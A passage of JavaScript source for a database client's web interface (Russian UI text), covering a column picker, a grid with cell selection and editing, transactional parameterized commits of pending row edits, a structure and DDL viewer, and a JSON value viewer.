    if (!cols.length) { toast('Нет данных'); return; }
    t.hidden = t.hidden instanceof Set ? t.hidden : new Set(t.hidden || []);
    t.colOrder = (t.colOrder && t.colOrder.length ? t.colOrder.filter((n) => cols.includes(n)) : cols.slice());
    for (const c of cols) if (!t.colOrder.includes(c)) t.colOrder.push(c);
    const { m, close } = makeModal('<h2>Столбцы</h2>'); m.classList.add('db-modal');
    const hint = el('div', 'db-cols-hint', 'Галочка — показать колонку. Стрелками или перетаскиванием меняйте порядок.');
    m.appendChild(hint);
    const list = el('div', 'db-cols-list');
    const rebuild = () => {
      list.innerHTML = '';
      t.colOrder.forEach((name, pos) => {
        const row = el('div', 'db-cols-row'); row.draggable = true; row.dataset.pos = pos;
        const cb = el('input'); cb.type = 'checkbox'; cb.checked = !t.hidden.has(name);
        cb.onchange = () => { if (cb.checked) t.hidden.delete(name); else t.hidden.add(name); };
        const up = iconBtn('drow-act', 'chevron-up', 'Выше', 12); up.disabled = pos === 0; up.onclick = () => { if (pos > 0) { const a = t.colOrder; [a[pos - 1], a[pos]] = [a[pos], a[pos - 1]]; rebuild(); } };
        const down = iconBtn('drow-act', 'chevron-down', 'Ниже', 12); down.disabled = pos === t.colOrder.length - 1; down.onclick = () => { const a = t.colOrder; if (pos < a.length - 1) { [a[pos + 1], a[pos]] = [a[pos], a[pos + 1]]; rebuild(); } };
        row.append(cb, el('span', 'db-cols-name', name), up, down);
        row.ondragstart = (ev) => { ev.dataTransfer.setData('text/plain', String(pos)); row.classList.add('drag'); };
        row.ondragend = () => row.classList.remove('drag');
        row.ondragover = (ev) => { ev.preventDefault(); row.classList.add('over'); };
        row.ondragleave = () => row.classList.remove('over');
        row.ondrop = (ev) => { ev.preventDefault(); row.classList.remove('over'); const from = +ev.dataTransfer.getData('text/plain'); const to = pos; if (from !== to) { const a = t.colOrder; const [it] = a.splice(from, 1); a.splice(to, 0, it); rebuild(); } };
        list.appendChild(row);
      });
    };
    rebuild();
    m.appendChild(list);
    const acts = el('div', 'gm-actions'); acts.style.marginTop = '12px';
    const showAll = el('button', 'btn', 'Показать все'); showAll.onclick = () => { t.hidden.clear(); rebuild(); };
    const reset = el('button', 'btn', 'Сбросить порядок'); reset.onclick = () => { t.colOrder = cols.slice(); rebuild(); };
    const apply = el('button', 'btn primary', 'Применить'); apply.onclick = () => { close(); renderTabBody($('#db-tabbody')); };
    acts.append(showAll, reset, apply); m.appendChild(acts);
  }

  // ---- edit buffer: pending edits / deletes / inserts → transactional commit
  // Перезапрос таблицы с несохранёнными правками: сперва спросить и сбросить буфер (правки хранятся
  // по номеру строки, после перезапроса номера указывали бы на другие строки).
  function guardPending(t, fn) {
    if (!pendingCount(t)) { fn(); return; }
    showConfirm('Отменить правки?', `Несохранённых изменений: ${pendingCount(t)}. Перезагрузка их сбросит.`, 'Отменить правки', () => { clearBuffer(t); fn(); });
  }
  function pendingCount(t) { const b = t.buffer; if (!b) return 0; return Object.keys(b.edits).length + b.deletes.size + b.inserts.filter((o) => Object.keys(o).length).length; }
  function clearBuffer(t) { t.buffer = { edits: {}, deletes: new Set(), inserts: [] }; }
  // force every open table tab to re-query on its next render (after a commit / schema refresh)
  function invalidateTableCaches() { for (const t of tabs) if (t.kind === 'table') t._force = true; }
  // ---- параметризованные операторы буфера правок ----
  // ЗНАЧЕНИЯ ячеек НИКОГДА не склеиваем в текст запроса: обратный слэш ломал литерал в MySQL
  // (backslash-escapes), а строковый ключ «0123» уходил числом и WHERE попадал не в ту строку.
  // Каждый оператор — { sql (с плейсхолдерами), params, preview (текст для показа/prodGuard) }.
  function phFactory() {
    const pg = dbActiveConn && dbActiveConn.type === 'postgres';
    let n = 0;
    return () => { n++; return pg ? '$' + n : '?'; };
  }
  function pkWhere(meta, rowValues, columns, ph, params) {
    const pk = meta.columns.filter((c) => c.pk);
    return pk.map((c) => { params.push(rowValues[columns.indexOf(c.name)]); return `${qIdent(c.name)} = ${ph()}`; }).join(' AND ');
  }
  function pkWherePreview(meta, rowValues, columns) {
    return meta.columns.filter((c) => c.pk).map((c) => `${qIdent(c.name)} = ${lit(rowValues[columns.indexOf(c.name)])}`).join(' AND ');
  }
  function buildChangeStatements(t, meta) {
    const cols = t.lastResult.columns; const rows = t.lastResult.rows; const b = t.buffer; const out = [];
    const tq = qual(t.schema, t.table);
    for (const ri of Object.keys(b.edits)) {
      if (b.deletes.has(+ri)) continue; // deleted wins
      const entries = Object.entries(b.edits[ri]);
      if (!entries.length) continue;
      const ph = phFactory(); const params = [];
      const set = entries.map(([col, val]) => { params.push(val); return `${qIdent(col)} = ${ph()}`; }).join(', ');
      const where = pkWhere(meta, rows[ri], cols, ph, params);
      const setPrev = entries.map(([col, val]) => `${qIdent(col)} = ${lit(val)}`).join(', ');
      out.push({ expect: 1, sql: `UPDATE ${tq} SET ${set} WHERE ${where}`, params, preview: `UPDATE ${tq} SET ${setPrev} WHERE ${pkWherePreview(meta, rows[ri], cols)};` });
    }
    for (const ri of b.deletes) {
      const ph = phFactory(); const params = [];
      const where = pkWhere(meta, rows[ri], cols, ph, params);
      out.push({ expect: 1, sql: `DELETE FROM ${tq} WHERE ${where}`, params, preview: `DELETE FROM ${tq} WHERE ${pkWherePreview(meta, rows[ri], cols)};` });
    }
    for (const obj of b.inserts) {
      const keys = Object.keys(obj); if (!keys.length) continue;
      const ph = phFactory(); const params = [];
      const vals = keys.map((k) => { params.push(obj[k]); return ph(); }).join(', ');
      out.push({ sql: `INSERT INTO ${tq} (${keys.map(qIdent).join(', ')}) VALUES (${vals})`, params, preview: `INSERT INTO ${tq} (${keys.map(qIdent).join(', ')}) VALUES (${keys.map((k) => lit(obj[k])).join(', ')});` });
    }
    return out;
  }
  const stmtsPreview = (stmts) => stmts.map((s) => s.preview).join('\n');
  function renderChangesBar(t, meta, hostEl) {
    hostEl.innerHTML = ''; const n = pendingCount(t); if (!n) return;
    const bar = el('div', 'db-changes');
    bar.appendChild(el('span', 'db-changes-info', `Изменений: ${n}`));
    const prev = el('button', 'btn', 'Просмотр SQL'); prev.onclick = () => { const sql = stmtsPreview(buildChangeStatements(t, meta)); const { m } = makeModal(`<h2>Изменения (SQL)</h2><pre class="db-ddl-pre" style="max-height:60vh">${sql.replace(/[&<>]/g, (c) => ({ '&': '&amp;', '<': '&lt;', '>': '&gt;' }[c]))}</pre>`); m.classList.add('db-modal'); };
    const apply = el('button', 'btn primary', 'Применить'); apply.onclick = () => {
      const stmts = buildChangeStatements(t, meta); if (!stmts.length) return;
      // в БД уезжают { sql, params } — значения отдельно от текста; preview нужен только для показа
      // Пока пачка применяется, повторный «Применить» не идёт: двойной клик вставил бы новые строки дважды.
      const doApply = async () => {
        if (t._applying) return;
        t._applying = true; apply.disabled = true;
        let r;
        try { r = await lite.db.transaction(dbActiveId, stmts.map(({ sql, params, expect }) => ({ sql, params, expect }))); }
        finally { t._applying = false; apply.disabled = false; }
        if (r && r.ok) { toast(`Применено: ${r.count}`); clearBuffer(t); t._force = true; renderTabBody($('#db-tabbody')); } else toast((r && r.error) || 'Ошибка применения', { kind: 'err' });
      };
      prodGuard(stmtsPreview(stmts), doApply);
    };
    const roll = el('button', 'btn', 'Откатить'); roll.onclick = () => { clearBuffer(t); renderTabBody($('#db-tabbody')); };
    bar.append(prev, apply, roll); hostEl.appendChild(bar);
  }

  async function renderStructure(body, t) {
    const host2 = el('div', 'db-struct'); body.appendChild(host2);
    host2.innerHTML = '<div class="git-loading">Чтение структуры…</div>';
    const meta = await getMeta(t.schema, t.table);
    host2.innerHTML = '';
    if (meta.error) { host2.appendChild(el('div', 'docker-err', meta.error)); return; }
    if (!t.view && !dbActiveConn.readOnly) { const edBar = el('div', 'db-ddl-bar'); const edBtn = el('button', 'btn', 'Изменить структуру…'); edBtn.onclick = () => tableEditor(t.schema, t.table); edBar.appendChild(edBtn); host2.appendChild(edBar); }
    if (!t.view) lite.db.objectInfo(dbActiveId, t.schema, t.table).then((inf) => { if (inf && !inf.error) { const line = el('div', 'db-struct-info'); const rows = inf.rows != null && inf.rows >= 0 ? humanCount(inf.rows) : '≈?'; line.textContent = `Размер: ${humanBytes(inf.size)}  ·  строк (оценка): ${rows}`; host2.insertBefore(line, host2.firstChild); } });
    const tbl = document.createElement('table'); tbl.className = 'db-struct-table';
    tbl.innerHTML = '<thead><tr><th>#</th><th>Колонка</th><th>Тип</th><th>NULL</th><th>Ключ</th><th>По умолчанию</th></tr></thead>';
    const tb = document.createElement('tbody');
    meta.columns.forEach((c, i) => {
      const tr = document.createElement('tr');
      const key = c.pk ? 'PK' : c.fk ? `FK → ${c.fk.table}.${c.fk.column}` : '';
      for (const v of [String(i + 1), c.name, c.type, c.nullable ? 'YES' : 'NOT NULL', key, c.default || '']) { const td = document.createElement('td'); td.textContent = v; tr.appendChild(td); }
      tb.appendChild(tr);
    });
    tbl.appendChild(tb); host2.appendChild(tbl);
    if (meta.indexes && meta.indexes.length) {
      host2.appendChild(el('h4', 'db-struct-h', 'Индексы'));
      const it = document.createElement('table'); it.className = 'db-struct-table';
      it.innerHTML = '<thead><tr><th>Имя</th><th>Уникальный</th><th>Колонки</th></tr></thead>';
      const itb = document.createElement('tbody');
      for (const ix of meta.indexes) { const tr = document.createElement('tr'); for (const v of [ix.name, ix.unique ? 'да' : '', ix.columns.join(', ')]) { const td = document.createElement('td'); td.textContent = v; tr.appendChild(td); } itb.appendChild(tr); }
      it.appendChild(itb); host2.appendChild(it);
    }
  }

  async function renderDdlTab(body, t) {
    const wrap = el('div', 'db-ddl'); body.appendChild(wrap); wrap.innerHTML = '<div class="git-loading">…</div>';
    let ddl, err;
    if (t.objKind === 'function' || t.objKind === 'procedure' || t.objKind === 'sequence') { const r = await lite.db.objectDdl(dbActiveId, t.schema, t.table, t.objKind); if (r.error) err = r.error; else ddl = r.ddl; }
    else { const meta = await getMeta(t.schema, t.table); if (meta.error) err = meta.error; else ddl = meta.ddl; }
    wrap.innerHTML = '';
    if (err) { wrap.appendChild(el('div', 'docker-err', err)); return; }
    const bar = el('div', 'db-ddl-bar');
    const copy = el('button', 'btn', 'Копировать'); copy.onclick = () => { lite.copyText(ddl || ''); toast('DDL скопирован'); };
    bar.appendChild(copy); wrap.appendChild(bar);
    const pre = el('pre', 'db-ddl-pre'); pre.dataset.noI18n = ''; pre.textContent = ddl || '(DDL недоступен)'; wrap.appendChild(pre);
  }

  // ============================================================ GRID (typed, sortable, resizable, selectable)
  // Двоичное (BLOB MySQL/SQLite приходит Uint8Array) — hex, а не JSON-объект {"0":137,"1":80,…}.
  function fmtVal(v) {
    if (v === null || v === undefined) return null;
    if (isBinary(v)) return '0x' + hexOf(v.length > 256 ? v.subarray(0, 256) : v).toUpperCase() + (v.length > 256 ? `… (${v.length} Б)` : '');
    if (typeof v === 'object') return JSON.stringify(v);
    return String(v);
  }
  function paintCell(td, v) { const s = fmtVal(v); if (s === null) { td.textContent = 'NULL'; td.classList.add('db-null'); } else { td.classList.remove('db-null'); let disp = s; if (disp.length > 300) disp = disp.slice(0, 300) + '…'; td.textContent = disp; } }
  const trimNum = (n) => Number.isInteger(n) ? String(n) : (Math.abs(n) >= 1000 ? n.toFixed(2) : n.toPrecision(6).replace(/\.?0+$/, ''));
  function fmtStats(stat) { if (!stat) return ''; let s = `выбрано ячеек: ${stat.count}`; if (stat.num) s += `  ·  сумма ${trimNum(stat.sum)}  ·  сред. ${trimNum(stat.avg)}  ·  мин ${trimNum(stat.min)}  ·  макс ${trimNum(stat.max)}  ·  чисел ${stat.num}`; return s; }
  function makeGrid(opts) {
    const { columns, colTypes, rows, sortState, onSort, editable, onCellMenu, buffer, onBufferChange } = opts;
    const types = colTypes || columns.map(() => 'text');
    // column order/visibility/widths (original indices) — see renderTableTab for name↔index mapping
    const hidden = opts.hiddenCols instanceof Set ? opts.hiddenCols : new Set();
    let order = (opts.colOrder && opts.colOrder.length ? opts.colOrder.slice() : columns.map((_, i) => i)).filter((i) => i >= 0 && i < columns.length);
    for (let i = 0; i < columns.length; i++) if (!order.includes(i)) order.push(i);
    const widths = opts.colWidths || {};
    const vis = order.filter((i) => !hidden.has(i));   // visible original indices, in display order
    const wrap = el('div', 'db-grid');
    const tbl = document.createElement('table');
    // apply a column width across header + all its body cells (px=null clears it).
    // also mutate the local `widths` map so virtualized rows created later inherit it.
    const applyW = (ci, px) => {
      if (px == null) delete widths[ci]; else widths[ci] = px;
      wrap.querySelectorAll(`[data-c="${ci}"]`).forEach((cell) => { cell.style.width = cell.style.minWidth = cell.style.maxWidth = px == null ? '' : px + 'px'; });
    };
    // header
    const thead = document.createElement('thead'); const htr = document.createElement('tr');
    const corner = document.createElement('th'); corner.className = 'db-rownum-h'; corner.textContent = '#'; htr.appendChild(corner);
    for (const ci of vis) {
      const c = columns[ci];
      const th = document.createElement('th'); th.className = 'db-c-' + (types[ci] || 'text'); th.dataset.c = ci;
      const lab = el('span', 'db-th-label', c); lab.dataset.noI18n = ''; th.appendChild(lab);
      if (sortState && sortState.col === c) th.appendChild(el('span', 'db-sort', sortState.dir === 'asc' ? ' ▲' : ' ▼'));
      if (onSort) { lab.style.cursor = 'pointer'; lab.onclick = () => onSort(c); }
      if (opts.onHeaderMenu) th.oncontextmenu = (e) => { e.preventDefault(); opts.onHeaderMenu(e, c, ci); };
      if (widths[ci]) { th.style.width = th.style.minWidth = th.style.maxWidth = widths[ci] + 'px'; }
      const grip = el('span', 'db-col-grip'); th.appendChild(grip); colGrip(grip, th, ci, applyW, opts.onColWidth);
      htr.appendChild(th);
    }
    thead.appendChild(htr); tbl.appendChild(thead);
    // body
    const tb = document.createElement('tbody');
    tb.dataset.noI18n = '';
    const sel = new Set(); let anchor = null, dragging = false, cur = null;
    const cellKey = (r, c) => r + ':' + c;
    const currentCellVal = (ri, ci) => {
      const ed = buffer && buffer.edits[ri];
      return ed && (columns[ci] in ed) ? ed[columns[ci]] : (rows[ri] && rows[ri][ci]);
    };
    // Текст ИМЕННО выделенных ячеек (row-major): ячейки строки — через таб, строки — с новой строки.
    // В отличие от прямоугольника «уникальные строки × колонки» честно работает и для точечного
    // Ctrl-выделения: чужие ячейки в текст не попадают.
    function selText() {
      const cells = [...sel].map((k) => k.split(':').map(Number)).sort((a, b) => a[0] - b[0] || a[1] - b[1]);
      const byRow = new Map();
      for (const [r, c] of cells) { if (!byRow.has(r)) byRow.set(r, []); byRow.get(r).push(c); }
      return [...byRow.entries()].map(([r, cols]) => cols.map((c) => { const v = currentCellVal(r, c); return v == null ? '' : fmtVal(v); }).join('\t')).join('\n');
    }
    function reportSel() {
      if (!opts.onSelStats) return;
      if (!sel.size) { opts.onSelStats(null); return; }
      let count = 0; const nums = [];
      for (const k of sel) { const [r, c] = k.split(':').map(Number); const v = currentCellVal(r, c); count++; if (v != null) { const isNum = types[c] === 'number' || /^-?\d+(\.\d+)?$/.test(String(v)); if (isNum) { const n = Number(v); if (!Number.isNaN(n)) nums.push(n); } } }
      const stat = { count }; if (nums.length) { const sum = nums.reduce((a, b) => a + b, 0); stat.num = nums.length; stat.sum = sum; stat.avg = sum / nums.length; stat.min = Math.min(...nums); stat.max = Math.max(...nums); }
      opts.onSelStats(stat);
    }
    const VIRT = !editable && rows.length > 800;
    if (VIRT) {
      wrap.classList.add('db-grid-virtual');
      const ROWH = 23, OVER = 12;
      const spacerTop = document.createElement('tr'); const stc = document.createElement('td'); stc.colSpan = vis.length + 1; spacerTop.appendChild(stc);
      const spacerBot = document.createElement('tr'); const sbc = document.createElement('td'); sbc.colSpan = vis.length + 1; spacerBot.appendChild(sbc);
      let lo = -1, hi = -1;
      const renderWindow = () => {
        const vh = wrap.clientHeight || Math.round(innerHeight * 0.6);
        const start = Math.max(0, Math.floor(wrap.scrollTop / ROWH) - OVER);
        const end = Math.min(rows.length, Math.ceil((wrap.scrollTop + vh) / ROWH) + OVER);
        if (start === lo && end === hi) return; lo = start; hi = end;
        tb.innerHTML = '';
        stc.style.height = (start * ROWH) + 'px'; tb.appendChild(spacerTop);
        for (let i = start; i < end; i++) tb.appendChild(dataRow(rows[i], i));
        sbc.style.height = Math.max(0, (rows.length - end) * ROWH) + 'px'; tb.appendChild(spacerBot);
        paintSel();
      };
      tbl.appendChild(tb); wrap.appendChild(tbl);
      wrap.addEventListener('scroll', () => requestAnimationFrame(renderWindow));
      setTimeout(renderWindow, 0); renderWindow();
    } else {
      rows.forEach((rowv, ri) => tb.appendChild(dataRow(rowv, ri)));
      if (editable && buffer) buffer.inserts.forEach((obj, ii) => tb.appendChild(insertRow(obj, ii)));
      tbl.appendChild(tb); wrap.appendChild(tbl);
    }
    // Завершение драг-выделения ловим ОДНОРАЗОВЫМ слушателем, который вешаем в момент начала драга.
    // Раньше document-слушатель вешался на КАЖДЫЙ рендер грида и никогда не снимался: вкладка таблицы
    // перерисовывается на смене вкладки, сортировке и на каждом тике автообновления (от 5 с), а каждое
    // замыкание держало массив rows — за часы работы накапливались сотни слушателей и копий данных.
    const beginDrag = () => { dragging = true; document.addEventListener('mouseup', () => { dragging = false; }, { once: true }); };

    function dataRow(rowv, ri) {
      const tr = document.createElement('tr'); tr.dataset.ri = ri;
      if (buffer && buffer.deletes.has(ri)) tr.classList.add('db-row-del');
      const rn = document.createElement('td'); rn.className = 'db-rownum'; rn.textContent = String(ri + 1); tr.appendChild(rn);
      if (editable && buffer) rn.oncontextmenu = (e) => { e.preventDefault(); rowMenu(e, ri, tr); };
      for (const ci of vis) {
        const v0 = rowv[ci];
        const edited = buffer && buffer.edits[ri] && (columns[ci] in buffer.edits[ri]);
        const v = edited ? buffer.edits[ri][columns[ci]] : v0;
        const td = document.createElement('td'); td.className = 'db-c-' + (types[ci] || 'text'); td.dataset.r = ri; td.dataset.c = ci;
        if (edited) td.classList.add('db-edited');
        if (opts.fkCols && opts.fkCols.has(columns[ci]) && v != null) td.classList.add('db-fk');
        if (widths[ci]) { td.style.width = td.style.minWidth = td.style.maxWidth = widths[ci] + 'px'; }
        paintCell(td, v);
        td.onmousedown = (e) => {
          if (e.button !== 0) return;
          if (e.ctrlKey || e.metaKey) { // точечное выделение: Ctrl+клик добавляет/снимает отдельную ячейку
            e.preventDefault();
            const k = cellKey(ri, ci);
            if (sel.has(k)) sel.delete(k); else { sel.add(k); anchor = [ri, ci]; cur = [ri, ci]; }
            paintSel(); reportSel(); wrap.focus({ preventScroll: true });
            return;
          }
          if (e.shiftKey && anchor) { // Shift+клик: прямоугольник от якоря до кликнутой ячейки
            e.preventDefault();
            sel.clear();
            const [ar, ac] = anchor;
            for (let r = Math.min(ar, ri); r <= Math.max(ar, ri); r++) for (let c = Math.min(ac, ci); c <= Math.max(ac, ci); c++) sel.add(cellKey(r, c));
            cur = [ri, ci];
            paintSel(); reportSel(); wrap.focus({ preventScroll: true });
            return;
          }
          beginDrag(); sel.clear(); anchor = [ri, ci]; cur = [ri, ci]; sel.add(cellKey(ri, ci)); paintSel(); reportSel(); if (document.getElementById('db-valpanel')) showCellValue(currentCellVal(ri, ci), columns[ci]); wrap.focus({ preventScroll: true });
        };
        td.onmouseenter = () => { if (dragging && anchor) { sel.clear(); const [ar, ac] = anchor; for (let r = Math.min(ar, ri); r <= Math.max(ar, ri); r++) for (let c = Math.min(ac, ci); c <= Math.max(ac, ci); c++) sel.add(cellKey(r, c)); paintSel(); reportSel(); } };
        if (editable && buffer) td.ondblclick = () => startEdit(td, ri, ci, currentCellVal(ri, ci));
        if (onCellMenu) td.oncontextmenu = (e) => { e.preventDefault(); onCellMenu(e, currentCellVal(ri, ci), columns[ci], rowv, ri, { size: sel.size, text: selText }); };
        tr.appendChild(td);
      }
      return tr;
    }
    function insertRow(obj, ii) {
      const tr = document.createElement('tr'); tr.classList.add('db-row-insert');
      const rn = document.createElement('td'); rn.className = 'db-rownum'; rn.textContent = '＋'; tr.appendChild(rn);
      for (const ci of vis) {
        const col = columns[ci];
        const td = document.createElement('td'); td.className = 'db-c-' + (types[ci] || 'text'); td.dataset.c = ci;
        const has = col in obj; paintCell(td, has ? obj[col] : null); if (!has) td.classList.add('db-null');
        if (widths[ci]) { td.style.width = td.style.minWidth = td.style.maxWidth = widths[ci] + 'px'; }
        td.ondblclick = () => startEditInsert(td, ii, col);
        tr.appendChild(td);
      }
      return tr;
    }
    function startEdit(td, ri, ci, v) {
      if (td.querySelector('.db-cell-edit')) return;
      if (isBinary(v)) { toast('Двоичные данные в таблице не правятся — используйте SQL-консоль'); return; }
      // в поле — текст значения (объект JSON — как JSON, а не «[object Object]»)
      const start = v == null ? '' : fmtVal(v);
      const inp = el('input', 'db-cell-edit'); inp.value = start;
      inp.ondblclick = (e) => e.stopPropagation();
      td.textContent = ''; td.appendChild(inp); inp.focus(); inp.select();
      const fin = (commit) => {
        // клик мимо без изменений — не правка: раньше любой двойной клик и уход фокуса записывали ячейку в буфер
        if (commit && inp.value !== start) { const nv = inp.value === '' ? null : inp.value; buffer.edits[ri] = buffer.edits[ri] || {}; buffer.edits[ri][columns[ci]] = nv; td.classList.add('db-edited'); paintCell(td, nv); onBufferChange && onBufferChange(); }
        else paintCell(td, v);
      };
      inp.onblur = () => fin(true);
      inp.onkeydown = (e) => { if (e.key === 'Enter') { e.preventDefault(); inp.blur(); } else if (e.key === 'Escape') { inp.onblur = null; fin(false); } };
    }
    function startEditInsert(td, ii, col) {
      const cur = col in buffer.inserts[ii] ? buffer.inserts[ii][col] : '';
      const inp = el('input', 'db-cell-edit'); inp.value = cur == null ? '' : String(cur);
      td.textContent = ''; td.appendChild(inp); inp.focus(); inp.select();
      const fin = (commit) => {
        if (commit) { const nv = inp.value === '' ? null : inp.value; buffer.inserts[ii][col] = nv; td.classList.remove('db-null'); paintCell(td, nv); onBufferChange && onBufferChange(); }
        else { const has = col in buffer.inserts[ii]; paintCell(td, has ? buffer.inserts[ii][col] : null); if (!has) td.classList.add('db-null'); }
      };
      inp.onblur = () => fin(true);
      inp.onkeydown = (e) => { if (e.key === 'Enter') { e.preventDefault(); inp.blur(); } else if (e.key === 'Escape') { inp.onblur = null; fin(false); } };
    }
    function rowMenu(e, ri, tr) {
      const del = buffer.deletes.has(ri);
      showMenu(e.clientX, e.clientY, [{ label: del ? 'Отменить удаление' : 'Удалить строку', danger: !del, action: () => { if (del) buffer.deletes.delete(ri); else buffer.deletes.add(ri); tr.classList.toggle('db-row-del', !del); onBufferChange && onBufferChange(); } }]);
    }
    function paintSel() { tb.querySelectorAll('td.sel').forEach((x) => x.classList.remove('sel')); for (const k of sel) { const [r, c] = k.split(':'); const td = tb.querySelector(`td[data-r="${r}"][data-c="${c}"]`); if (td) td.classList.add('sel'); } }
    wrap.tabIndex = 0;
    function ensureVisible(r) { const td = tb.querySelector(`td[data-r="${r}"]`); if (td) td.scrollIntoView({ block: 'nearest' }); else wrap.scrollTop = Math.max(0, r * 23 - wrap.clientHeight / 2); }
    function setCur(r, c, extend) {
      if (!rows.length) return;
      r = Math.max(0, Math.min(rows.length - 1, r));
      if (!vis.includes(c)) c = vis.length ? vis[0] : 0;
      if (extend && anchor) { sel.clear(); const [ar, ac] = anchor; for (let rr = Math.min(ar, r); rr <= Math.max(ar, r); rr++) for (let cc = Math.min(ac, c); cc <= Math.max(ac, c); cc++) sel.add(cellKey(rr, cc)); }
      else { sel.clear(); anchor = [r, c]; sel.add(cellKey(r, c)); }
      cur = [r, c]; ensureVisible(r); paintSel(); reportSel();
      if (document.getElementById('db-valpanel') && rows[r]) showCellValue(currentCellVal(r, c), columns[c]);
    }
    wrap.addEventListener('keydown', (e) => {
      if ((e.ctrlKey || e.metaKey) && e.key.toLowerCase() === 'c' && sel.size) {
        e.preventDefault();
        lite.copyText(selText()); toast(`Скопировано ячеек: ${sel.size}`); return;
      }
      if (!rows.length) return;
      const NAV = ['ArrowUp', 'ArrowDown', 'ArrowLeft', 'ArrowRight', 'Home', 'End', 'PageUp', 'PageDown'];
      if (NAV.includes(e.key)) {
        e.preventDefault(); if (!cur) cur = [0, vis[0] || 0]; let [r, c] = cur;
        let vp = Math.max(0, vis.indexOf(c));   // position within visible order
        if (e.key === 'ArrowUp') r--; else if (e.key === 'ArrowDown') r++;
        else if (e.key === 'ArrowLeft') c = vis[Math.max(0, vp - 1)]; else if (e.key === 'ArrowRight') c = vis[Math.min(vis.length - 1, vp + 1)];
        else if (e.key === 'Home') { c = vis[0]; if (e.ctrlKey) r = 0; } else if (e.key === 'End') { c = vis[vis.length - 1]; if (e.ctrlKey) r = rows.length - 1; }
        else if (e.key === 'PageUp') r -= 20; else if (e.key === 'PageDown') r += 20;
        setCur(r, c, e.shiftKey); return;
      }
      if (e.key === 'Escape') { sel.clear(); cur = null; paintSel(); reportSel(); return; }
      if (e.key === 'Enter' && editable && buffer && cur) {
        e.preventDefault();
        const [er, ec] = cur; const td = tb.querySelector(`td[data-r="${er}"][data-c="${ec}"]`);
        if (td && rows[er]) startEdit(td, er, ec, currentCellVal(er, ec));
      }
    });
    function addInsertRow() { if (!editable || !buffer) return; buffer.inserts.push({}); tb.appendChild(insertRow(buffer.inserts[buffer.inserts.length - 1], buffer.inserts.length - 1)); onBufferChange && onBufferChange(); }
    return { element: wrap, addInsertRow, selection: () => [...sel].map((k) => k.split(':').map(Number)) };
  }
  function colGrip(grip, th, ci, applyW, onColWidth) {
    grip.onmousedown = (e) => {
      e.preventDefault(); e.stopPropagation();
      const startX = e.clientX, startW = th.getBoundingClientRect().width;
      let last = startW;
      const move = (ev) => { last = Math.max(40, startW + ev.clientX - startX); applyW(ci, last); };
      const up = () => { document.removeEventListener('mousemove', move); document.removeEventListener('mouseup', up); document.body.classList.remove('db-col-resizing'); if (onColWidth) onColWidth(ci, Math.round(last)); };
      document.body.classList.add('db-col-resizing');
      document.addEventListener('mousemove', move); document.addEventListener('mouseup', up);
    };
    // double-click the grip → auto-fit (clear fixed width for this column)
    grip.ondblclick = (e) => { e.preventDefault(); e.stopPropagation(); applyW(ci, null); if (onColWidth) onColWidth(ci, null); };
  }

  // cell value viewer — right slide-in panel with JSON auto-detect, syntax highlight, fold/unfold
  function detectValue(v) {
    if (v == null) return { kind: 'null' };
    if (isBinary(v)) return { kind: 'text', text: fmtVal(v) };
    if (typeof v === 'object') return { kind: 'json', data: v };
    const s = String(v);
    if (typeof v === 'boolean') return { kind: 'bool', text: s };
    if (typeof v === 'number') return { kind: 'number', text: s };
    if (/^\s*[[{]/.test(s)) { try { return { kind: 'json', data: JSON.parse(s) }; } catch (_) {} }
    if (/^\s*<[a-zA-Z?!]/.test(s) && /<\/[a-zA-Z]|\/>/.test(s)) return { kind: 'xml', text: s };
    if (/^-?\d+(\.\d+)?$/.test(s.trim())) return { kind: 'number', text: s.trim() };
    return { kind: 'text', text: s };
  }
  // ---- JSON viewer model: a v-tree carrying persistent collapsed state per node
  function jvBuild(val) {
    if (Array.isArray(val)) return { kind: 'arr', collapsed: false, entries: val.map((v, i) => [i, jvBuild(v)]) };
    if (val && typeof val === 'object') return { kind: 'obj', collapsed: false, entries: Object.entries(val).map(([k, v]) => [k, jvBuild(v)]) };
    return { kind: 'prim', value: val };
  }
  function jvSetDeep(node, val) { if (node.kind === 'prim') return; node.collapsed = val; for (const [, c] of node.entries) jvSetDeep(c, val); }
  function jvValSpan(val) {
    if (val === null) return { cls: 'jv-null', text: 'null' };
    const t = typeof val;
    if (t === 'number') return { cls: 'jv-num', text: String(val) };
    if (t === 'boolean') return { cls: 'jv-bool', text: String(val) };
    return { cls: 'jv-str', text: JSON.stringify(val) };
  }
  // flatten v-tree → ordered line descriptors honouring each node's collapsed flag
  function jvFlatten(node, key, depth, isLast, out) {
    const comma = isLast ? '' : ',';
    const keyParts = key != null ? [{ cls: 'jv-key', text: JSON.stringify(key) }, { cls: 'jv-colon', text: ': ' }] : [];
    if (node.kind === 'prim') { out.push({ depth, foldable: false, parts: [...keyParts, jvValSpan(node.value), comma && { cls: 'jv-punc', text: comma }].filter(Boolean) }); return; }
    const isArr = node.kind === 'arr'; const open = isArr ? '[' : '{', close = isArr ? ']' : '}'; const n = node.entries.length;
    if (n === 0) { out.push({ depth, foldable: false, parts: [...keyParts, { cls: 'jv-brace', text: open + close }, comma && { cls: 'jv-punc', text: comma }].filter(Boolean) }); return; }
    if (node.collapsed) { out.push({ depth, foldable: true, collapsed: true, node, parts: [...keyParts, { cls: 'jv-brace', text: open }, { cls: 'jv-ell', text: ' … ' }, { cls: 'jv-brace', text: close }, comma && { cls: 'jv-punc', text: comma }, { cls: 'jv-count', text: ` ${n}` }].filter(Boolean) }); return; }
    out.push({ depth, foldable: true, collapsed: false, node, parts: [...keyParts, { cls: 'jv-brace', text: open }] });
    node.entries.forEach(([k, c], i) => jvFlatten(c, isArr ? null : k, depth + 1, i === n - 1, out));
    out.push({ depth, foldable: false, parts: [{ cls: 'jv-brace', text: close }, comma && { cls: 'jv-punc', text: comma }].filter(Boolean) });
  }
  function jvMetrics(data) {
    const compact = JSON.stringify(data) || '';
    let objects = 0, arrays = 0, totalKeys = 0, values = 0, maxDepth = 0;
    (function walk(v, d) { if (d > maxDepth) maxDepth = d; if (Array.isArray(v)) { arrays++; v.forEach((x) => walk(x, d + 1)); } else if (v && typeof v === 'object') { objects++; const ks = Object.keys(v); totalKeys += ks.length; ks.forEach((k) => walk(v[k], d + 1)); } else values++; })(data, 1);
    const topLevel = Array.isArray(data) ? data.length : (data && typeof data === 'object' ? Object.keys(data).length : 0);
    const bytes = new TextEncoder().encode(compact).length;
    return { chars: compact.length, bytes, topLevel, maxDepth, totalKeys, objects, arrays, values, rootType: Array.isArray(data) ? 'массив' : 'объект' };
  }
  function jvFmtBytes(n) { if (n < 1024) return n + ' Б'; if (n < 1048576) return (n / 1024).toFixed(1) + ' КБ'; return (n / 1048576).toFixed(2) + ' МБ'; }
